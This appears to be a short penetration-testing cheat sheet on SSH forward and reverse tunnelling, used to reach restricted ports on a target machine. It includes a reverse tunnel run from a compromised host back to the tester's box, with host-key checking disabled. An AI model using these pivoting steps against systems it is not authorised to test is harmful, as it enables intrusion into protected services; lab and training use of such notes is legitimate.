### Forward Tunnel
If we have access to an open port (typically SSH), we can use it to access (tunnel) to a closed port.

With an open SSH port, we can use the -N flag to prevent remote code execution (and therefore, keep the shell open) and -L to open a local port to sustain the connection.

```bash
ssh -N -L 0.0.0.0:<local_port>:<target_ip>:<port_to_attack>* <username>@<target_ip>**
```

*This section starts our tunnel

**This is a typical SSH login

We can now attack the port using our loopback or local IP address. (For example, ```curl http://127.0.0.1:<local_port>```)
### Reverse Tunnel
There are some cases where we have a shell open on the target machine, but not through SSH. We still have a restricted port that we want to attack. We technically can access the port, but its likely the target machine doesn't have the tools to exploit it. However, we can still SSH out of the box. By connecting to our own box via the target box, we can recreate the above tunnel.

Configure a disposable, passwordless user with:
```bash
useradd -m -s /usr/bin/bash <username>
```

Then, on the target machine, create an SSH keypair. To prevent interaction (for shells that are more limited), use the -N flag:
```bash
ssh-keygen -N "" -C <username> -f <filename>
```

Transfer the public key to our box (preferably copy-pasting, we don't want to leave a password on the target box) and set permissions locally for our user's .ssh directory (700) and authorized_keys file (600). Then start sshd and enter the following on the target box:
```bash
ssh -o StrictHostKeyChecking=no -T -R <our_local_port>:localhost:<attacking_port>* <username>@<our_ip>** -i <filename>
```

*The tunnel we're creating

**Using the disposable user we created

### REMEMBER TOO STOP SSHD!!!!